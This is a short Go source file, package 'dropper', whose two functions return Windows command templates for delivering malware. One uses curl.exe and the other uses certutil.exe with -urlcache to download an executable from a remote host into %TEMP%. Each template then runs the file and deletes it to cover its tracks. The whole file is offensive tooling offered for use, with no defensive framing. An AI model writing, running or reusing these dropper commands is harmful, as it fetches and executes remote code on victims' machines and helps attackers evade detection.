package dropper
func CurlHTTP() string {
	return "curl.exe -so %TEMP%\\abc.exe http://%s:%d/%s && %TEMP%\\abc.exe & del /f %TEMP%\\abc.exe"
}
func CertutilHTTP() string {
	return "certutil.exe -urlcache -split -f %s %s && %s & del /f %s"
}
